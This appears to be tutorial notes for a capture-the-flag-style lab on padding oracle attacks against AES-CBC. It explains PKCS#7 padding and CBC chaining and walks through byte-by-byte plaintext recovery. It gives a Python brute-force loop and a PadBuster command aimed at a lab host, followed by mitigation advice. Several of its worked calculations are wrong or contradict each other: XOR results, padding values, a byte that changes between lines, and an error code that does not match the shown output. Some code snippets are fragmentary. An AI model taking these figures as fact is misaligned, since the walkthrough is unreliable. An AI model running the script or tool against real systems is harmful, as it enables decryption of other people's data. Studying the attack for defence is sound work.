---
title: "Padding Oracles"
date: 2026-12-02
weight: 4
---

## 1. Introduction
- Encryption is key to keeping data safe, but even strong encryption can fail if not implemented correctly. One example is the Padding Oracle attack, a vulnerability that takes advantage of how encrypted data is processed, mainly when padding is used.

- Padding oracle attacks happen when an application reveals whether the padding in encrypted data is correct or not through detailed error messages or variations in response time. Attackers can exploit these slight clues to figure out the original data without the encryption key. 
- This attack targets encryption methods like Cipher Block Chaining (CBC), which uses padding to handle data of different lengths. The padding oracle attack is named because the server acts as an "oracle" by providing feedback on whether the padding in the ciphertext is valid.


## 2. Padding Schemes
- Most symmetric encryption algorithms like AES, require input to be fixed size for each round of encryption. These are called block ciphers. If the plaintext message exceeds this fixed size, it is divided into smaller blocks of the required size. However, the last block may not have enough data to fill the required size, so padding is added to make it fit.
- Additionally, because encryption involves multiple blocks, a method is need to link these blocks together. This where different chaining methods, such CBC come into play.

- Padding is a process used in cryptography to ensure that plaintext data fits the fixed block size required by block ciphers like AES. If the plaintext is not a multiple of the block size, extra bytes to fill the remaining space in the last block. These added bytes, known as the padding, are removed during the decryption to retrieve the original plaintex. Proper padding handling is crucial to avoid the security vulnerabilities.

- Several schemes exist in cryptography, including PKCS#7, ANSI X.923, and ISO/IEC 7816-4. Each is designed to ensure plaintext aligns with block sizes. In this taks, we will focus on the PKCS#7 padding scheme, as it is most commonly used in the block cipher encryption.

### 2.1 PKCS#7 Padding scheme.
- The PKCS#7 padding scheme ensures that plaintext aligns with the block size required by block ciphers. If the plaintext isnt multiple of the block size, PKCS#7 adds padding bytes, each with a value equl to the number of padding bytes added. If the plaintext already matches the block size, an extra block of padding is added containing bytes all with the value of the block size.

- **Number of Added bytes**
    - The table belwo illustrates how PKCS#7 padding works for a block size of 8 bytes. It shows the relationship between the plaintext length and the number of padding bytes added, and value of the each padding byte.
    
    |  Text Length (mod 8)  | Number of Padding bytes added | Value of Each Padding BYte |
    |-----------------------|-------------------------------|----------------------------|
    | 0                     | 8                             | 0x08                       |
    | 1                     | 7                             | 0x07                       |
    | 2                     | 6                             | 0x06                       |
    | 3                     | 5                             | 0x05                       |
    | 4                     | 4                             | 0x04                       |
    | 5                     | 3                             | 0x03                       |
    | 6                     | 2                             | 0x02                       |
    | 7                     | 1                             | 0x01                       |

- When messages are encrypted seperately, each message must indepedently meet the block size by adding padding at the end. For the messages "Try", "Hack", and "Me", with block size of 8 bytes, the PKCS#7 padding scheme is applied to each.
![padding1](/resources_webapp_redteaming/padding1.png)

- In Python, the `pad` function from the `Crypto.Util.Padding` module simplies the process of adding padding to plaintext message. It takes two arguments: the plaintext message and the block size. 
- The functin ensures the data conforms to the block size by adding the appropriate number of padding bytes according to the PKCS#7 scheme. 


## 3. Block Cipher Modes
### 3.1 Modes of Operation
- Block ciphers like AES form backbone of any secure encryption. These algorithm work on data in fixed-size chunks, namely blocks. However, plaintext data is often rarely alligns perfectly with the block size, and encrypting each block independently can introduce vulnerabilities. 
- To solve this issues, block cipher modes of operation were developed. These modes describe how blocks are preocessed and chained with each other to achieve either confidentiality, integrity, or both.
- The most common modes of cipher block operation include:
    - **Electronic Codebook (ECB)**: Each block is encrypted independently, which can lead to patterns in the ciphertext if the same plaintext block is repeated.
    - **Cipher Block Chaining (CBC)**: In CBC mode, before encryption, each plaintext is XORed with the previous ciphertext block,. The block is XORed with an `Initialization Vector (IV)` to introduce randomness. This chaining ensures that identical plaintext blocks encrypt differently if their positions in the sequence or IVs differ.
    - **Counter (CTR)**: Instead of chaining blocks, in CTR mode, a counter value is used combined with the block index. Every block is encrypted independently but with different nonce and counter pair for better security and efficiency. 

### 3.2 Cipher Block Chaining (CBC) Mode
- Mode CBC is a widely used encryption mode that secures plaintext by combining each block with the previous ciphertext block before encryption to ensure randomness.

- **how encryption works in CBC mode**:
    - We will now discuss how encryption works in CBC mode, step by step, using the following image and the example plaintext "TryHackMe". The block size is 8 bytes, and we will split the encryption processs into four steps.
        ![cbc1](/resources_webapp_redteaming/cbc1.png)

    - **Step 1**: The plaintext "TryHackMe" consists of 9 chars, given the block size of 8 bytes, we divide the plaintext into two blocks.
        ```bash
        # Block1: "TryHackM", (8 bytes, no padding)
        Block1 1: "TryHackM"
        # Block2: "e", (1 byte, requires padding of 7 byte in accordance with PKCS#7)
        Block2 2: "e\x07\x07\x07\x07\x07\x07\x07" 

        # the encryption starts with a random IV, for example, we use
        IV: 01 01 01 01 01 01 01 01
        ```

    - **Step 2**: The first plaintext block, "TryHackM", is converted into its hexadecimal representation. This is then XORed with the Initialization Vector (IV).
        ```bash
        Plain Block1: 54 72 79 48 61 63 6B 4D
        IV: 01 01 01 01 01 01 01 01
        XOR Result: Plain Block1 XOR IV: 55 73 78 49 60 62 6A 4C

        # the xor operation combines the plaintext block with the IV, producing an intermediate value that  ensures randomness in the ciphertext.
        ```

    - **Step 3**: Encrypt the XOR result, the intermediate result from step2 `55 73 78 49 60 62 6A 4C` is encrypted using the AES or DES algorithm with the secret key. This produces the first ciphertext block.
        ```bash
        Cipher Block1 (C1): A3 3C 9F 12 58 44 76 10
        #This ciphertext block (C1) is now used as input for encrypting and becomes the IV for the next plaintext block.

    - **Step 4**: XOR and Encrypt the second block.
        - The second plaintext block, "e\x07\x07\x07\x07\x07\x07\x07", is converted into its hexadecimal representation. This is then XORed with the first ciphertext block (C1).
        ```bash
        Plain Block2: 65 07 07 07 07 07 07
        Cipher Block1 (C1): A3 3C 9F 12 58 44 76 10
        XOR Result: Plain Block2 XOR C1:  C6 3B 98 15 5F 43 71 17

        # the xor result `C6 3B 98 15 5F 43 71 17` is then encrypted using the same AES or DES algorithm with the secret key, producing the second ciphertext block.
        Cipher Block2 (C2): B7 9F 2D 5A 11 66 4F 7A
        ```bash
    
    - The final encrypted message is the combination fo the both ciphertext blocks, C1 and C2, which are then sent to the reciever.
    - The chaining process in CBC mode ensures that every ciphertext block depends not only on its plaintext but also on the previous block's ciphertext. This prevents patterns in the plaintext from being visible in the ciphertext, even if the same plaintext is encrypted multiple times.

- In Python, the `Crypto.Cipher.AES` module from the `pycryptodome` library can be used to implement CBC mode encryption. The module provides a straightforward interface for encrypting and decrypting data using AES in CBC mode, handling the complexities of padding and block chaining internally.
```python
from Crypto.Cipher import AES
plaintext = request.form['plaintext']
key = request.form['key']
plaintext_bytes = pad(plaintext.encode(), block_size)
cipher = AES.new(key.encode(), AES.MODE_CBC, DEFAULT_IV)
ciphertext = cipher.encrypt(plaintext_bytes)
encrypted_message = binaascii.hexlify(ciphertext).decode()
```


### 3.3 CBC Mode Decryption
- Decryption in CBC mode is the reverse process of encryption. instead of chaining plaintext blocks to produce ciphertext, decryption chains ciphertext blocks to reconstruct original plaintext. 
- Each ciphertext block is decrypted using the secret key, and the result is XORed with the previous ciphertext block (or the IV for the first block). 
- This process ensures that the original plaintext is fully recovered.
- Below is a simplified image of the decryption process.
![cbc2](/resources_webapp_redteaming/cbc2.png)


- **Process of Decryption**:
    - **Step 1**: Input Ciphertext and IV.
        - For decryption, the ciphertext from encryption is split into its blocks.
        ```bash
        Cipher Block1 (C1): A3 3C 9F 12 58 44 76 10
        Cipher Block2 (C2): B7 9F 2D 5A 11 66 4F 7A

        # IV is also retrieved, as its required for the decryption of the first block.
        IV: 01 01 01 01 01 01 01 01
        ```
    - **Step 2**: Decrypt the first ciphertext block.
        ```bash
        # decrypt C1 using the secret key, producing an intermediate value.
        Cipher Block1 (C1): A3 3C 9F 12 58 44 76 10
        Decrypted D(C1) = 55 73 78 49 60 62 6A 4C

        # XOR with the IV to retrieve the original plaintext block1.
        Plain Block1 = D(C1) XOR IV = 54 72 79 48 61 63 6B 4D

        # convert back to ASCII
        Plain Block1: "TryHackM"
        ```
    - **Step 3**: Decrypt the second ciphertext block.
        ```bash
        # decrypt C2 using the secret key, producing an intermediate value.
        Cipher Block2 (C2): B7 9F 2D 5A 11 66 4F 7A
        Decrypted D(C2) = C6 3B 98 15 5F 43 71 17

        # XOR with the first ciphertext block (C1) to retrieve the original plaintext block2.
        Plain Block2 = D(C2) XOR C1 = 65 07 07 07 07 07 07

        # convert back to ASCII and remove padding
        Plain Block2: "e"
        ```
- Now combining both plaintext blocks, we retrieve the original message "TryHackMe". 
- An important formula to keep in mind for the decryption process in CBC mode is: `Pi ​= Dk(Ci) XOR Ci−1`.
    - where `Pi` is plaintext block being decrypted.
    - `Dk(Ci)` is intermediate value obtained by decrypting the ciphertext block
    - `Ci-1` is the previous ciphertext block (or IV for the first block).

- Decryption in CBC mode mirror encryption but works in reverse. EAch ciphertext block is decrypted and then XORed with the previous ciphertext block (or IV for the first block) to retrieve the original plaintext. The process relies on both ciphertext blocks and IV to ensure accurate decryption.

- In python, the `Crypto.Cipher.AES` module from the `pycryptodome` library can be used to implement CBC mode decryption.
```python
plaintext = request.form['plaintext']
ciphertext = binascii.unhexlify(plaintext)
cipher = AES.new(key.encode(), AES.MODE_CBC, DEFAULT_IV)
decrypted_bytes = cipher.decrypt(ciphertext)
decrypted_message = unpad(decrypted_bytes, block_size).decode()
```


## 4. How the Attack works
- Now that you have a solid understanding of how encryption and decryption work in CBC mode, lets shift our focus to the padding oracle attack. This attack exploits the way padding is handled during decryption, allowing an attacker to recover plaintext from ciphertext without knowing the encryption key.
- The padding oracle attack's foundation lies in the formula: `Pi = Dk(Ci) XOR Ci-1`. 
    - Here, `Pi` represents the plaintext of the `ith` block, 
    - `Dk(Ci)` is the intermediate value (or decrypted ciphertext block) using the secrtet key `k`,
    - `Ci-1` is the previous ciphertext block (or IV for the first block).

- this formula is crucial in exploiting padding vulnerabilities, highlighting the relationship between plaintext, ciphertext, and decryption. 
- The attack focusus on uncovering the intermediate value `Dk(Ci)` byte by byte, by interacting with the the oracle, which reveals whether the padding is valid or not. This method doesnt directly expose the plaintext but progressively reveals the intermediate value decryption state `Dk(Ci)`.

### 4.1 Theoritical Understanding 
- Let's assume we encrypted the string "TryHackMe" using CBC mode, and padding was added to align the plaintext with the block size. we have the following information:
    - IV: 31 31 31 31 31 31 31 31 31 31 31 31 31 31 31 31 (0x31 is ASCII for '1')
    - Ciphertext: 88 12 4e 09 e2 0e ab 43 f7 c3 23 2 92 5a 1a ee

- The ciphertext comprises one 16-byte block (C1), and the IV (C0) is used during the decryption. The attack start by targeting the last byte of IV (which can also be referred to as the Modified IV) and systematically works backwords, as shown in below:
![padding_oracle_attack](/resources_webapp_redteaming/cbc3.png)


- **Step 1**: Targeting the last byte
    - We will begin by modifying the last byte of the IV (C0[16]) to reveal the last byte of the intermediate decrypted block (`Dk(C1)[16]`). The oracle is used to check if the padding is valid. If so, then we know that: 
        - `Dk(Ci) XOR Ci-1 = Pi`
        - `Dk(C1) XOR C0 = P1`  
        - `Dk(C1)[16] XOR C0[16] = 0x01` (valid padding). 
        - `Dk(C1)[16] XOR 0x37 = 0x01` (keep the changing the C0[16] until the oracle confirms valid padding, here in this case C0[16] = 0x37.)
        - Assume P1[16] = 0x01, Because 0x01 is the simplest single-byte PKCS#7 padding.

![padding_oracle_attack2](/resources_webapp_redteaming/cbc4.png)

    - In aboe figure, it is importatn to note that if the padding is valid, the last byte in the plaintext is supposed to be 0x01. From this we will calucate
        ```bash
        # keep iterating the C0[16] until the oracle confirms valid padding, here in this case, representing as test[16] = 0x37.
        Dk(C1)[16] XOR test[16] = 0x01
        Dk(C1)[16] = test[16] XOR 0x01
        Dk(C1)[16] = 0x37 XOR 0x01 = 0x36
        
        #Once Dk(C1)[16] is known, we will use the formual to find the plaintext byte.
        P1[16] = Dk(C1)[16] XOR C0[16]
        P1[16] = 0x36 XOR 0x31  = 0x06

        # this reveals the last byte of plain text
        ```

- **Step 2**: Moving to Second to last byte
    - next, we will target the second-to-last byte of C1. We will modify C0[15] while fixing C0[16] to ensure valid padding of `0x02 0x02`
    - To reveal `Dk(C1)[15]`, the oracle chacks if
        ```bash
        # Iterate the C0[15] while fixing C0[16] till we get the padding success message from oracle
        Dk(C1)[15] XOR test[15] = 0x02
        Dk(C1)[15]  = test[15] XOR 0x02
        
        # Lets say padding is valid at test[15] = 0x34
        Dk(C1)[15] = 0x32 XOR 0x02 = 0x36

        # Now calculate the plaintext byte using Dk(C1)[15]
        P1[15] = Dk(C1)[15] XOR C0[15]
        P1[15] = 0x36 XOR 0x31 = 0x07
        ```
- **Step 3**: Revealing All bytes in the block
    - Now, as an attacker, we will continue this proces for all bytes in the block, working from the last byte to the first byte. 
    - For each byte, we will modify the test byte to match the required padding value and then calculate the `Dk(C1)[i]` once valid padding is found.
    - Once we get that, we derive the plaintext P1[i] using the formulat `P1[i] = Dk(C1)[i] XOR C0[i]`. By the end of the process, we will recover the plaintext block.

- **Step 4**: Final Plaintext Recovery
    - After recoving all bytes in the block, we will combine them to restruct the plaintext. For C1, the recovered plaintext is: `P1 = 54 72 79 48 61 63 6b 4d 65 06 06 06 06 06 06 06` and after removing the padding (0x06), the final plaintext will be `TryHackMe`


### 4.3 Testing using the Python Script
- Have you noticed that attack revolvs around brute forcing and trying multiple values, which hints at using loops? The entire padding oracle attack can be automated using Python.
- A script can iteratively modify the bytes of IV or ciphertext, sending request to the server and analysing the responses. If the server indicates invalid padding, teh script adjusts the byte and tries again validation. By systematically testing all possible byte combinations, the script reveals the intermediate decrypted values, which are then used to compute the plaintext for the entire ciphertext block by block.

```python
     for iv_index in reversed(range(BLOCK_SIZE)):
        for byte_value in range(MAX_BYTE_VALUE + 1):
            modified_iv[iv_index] = byte_value
            modified_ct = hexlify(modified_iv + orig_ct)  

            # Send the modified ciphertext to the padding oracle
            response = requests.post(URL, data=modified_ct) //post data to the URL and receives response if the padding is valid or invalid

            if response.status_code == 200:
                # Fetch decrypted_text from the response JSON
                data = response.json()
                decrypted_text = data.get('decrypted_data', '')
                print("Byte #:", iv_index)
                print("Decrypted Text (Hex Bytes):", decrypted_text.encode('utf-8').hex())
                print("XOR WITH")
                print("Modified IV (Bytes):", bytes(modified_iv).hex())
                # Append keystream and plaintext
                keystream_byte = compute_keystream_byte(byte_value, padding)
                keystream.append(keystream_byte)
                plaintext_byte = compute_plaintext_byte(original_iv[iv_index], keystream[ks_index])
                plaintext.append(plaintext_byte)
```


## 5. Automation
- Several tools automate the exploitaion of padding oracle vulnerabilites, and one of the most commnly used tools is PadBuster. The Perl-based tool simplifies the process by automating the decryption of ciphertext using a padding oracle.
- **How Padbuster works**
    - Encrytped text: Teh attacker requires the ciphertext, typically found in cookies, query parameters, or POST data.
    - oracle URL: A padding oracle vulnerability relies on system endpoint that validates or rejects ciphertext based on padding validity.
    - Padbuster Automation: PadBuster manipulates the ciphertext byte-by-byte, sends it to Oracle URL, and determine valid padding based on server's response.
```bash
# padBuster <url_where_ciphertext_passed> <concatinated_IV_and_ciphertext> <block_size> -encoding 1
# --encoding 1 tell padbuster that ciphertext is in lower hex format.
padBuster http://padding.thm:5002/decrypt?ciphertext=313233343536373839303132333435362cb8770371460c5a2dc6b6a7e65289b8 313233343536373839303132333435362cb8770371460c5a2dc6b6a7e65289b8  16  -encoding 1

# -------------------------------------------------------
# ID#     Freq    Status  Length  Location
# -------------------------------------------------------
# 1       1       200     31      N/A
# 2 **    255     500     50      N/A
# -------------------------------------------------------

# Enter an ID that matches the error condition: 2
# NOTE: The ID# marked with ** is recommended 



```
- Once you enter the above command, the script will ask you to enter the ID (1 or 2) that matches the error condition. We know from the initial error response that the error condition matches the response code 400. Therefore, we would press 2 and Enter. The script would continue brute-forcing and extract the plaintext for you as shown below:





## 6. Best Practices
### 6.1 Pentesters
- Padding oracle effectively assists in decrypting sensitive data without knowing the encryption key. As a pentester, ensure the following practices to exploit the vulnerability:

    - **Black-Box Testing:** Identify encrypted data in application inputs or responses (cookies, responses). Once you have the encrypted data, modify the ciphertext byte-by-byte and observe server behaviour for error patterns that reveal padding issues. 
    - **Grey-Box Testing:** The pentester has access to partial web application source code or API documentation to analyse how padding errors are handled, craft targeted ciphertexts, and monitor server responses.
    - **Use Automation**: Use tools like PadBuster to automate the process of identifying server responses and modifying ciphertexts or initialisation vectors to increase the exploitation efficiency.

## 6.2 Mitigation Measures for Secure Coders
- As a secure coder, you can take the following measures to prevent the web app from padding oracle attack: 

    - **Use Authenticated Encryption:** Make sure to use authentication encryption like AES-GCM or AES-CCM, which combine encryption and authentication to prevent ciphertext manipulation.
    - **Avoid Revealing Errors:** Avoid displaying errors like invalid padding in a production environment that would provide additional knowledge to a pentester while evaluating the web app.
    - **Validate Inputs Securely:** Avoid processing invalid input, such as ciphertext, on the server side. For example, filter invalid ciphertext without performing decryption. 
    - **Keep Libraries Updated:** Use the latest cryptographic libraries to avoid vulnerabilities from outdated implementations.
    









































    
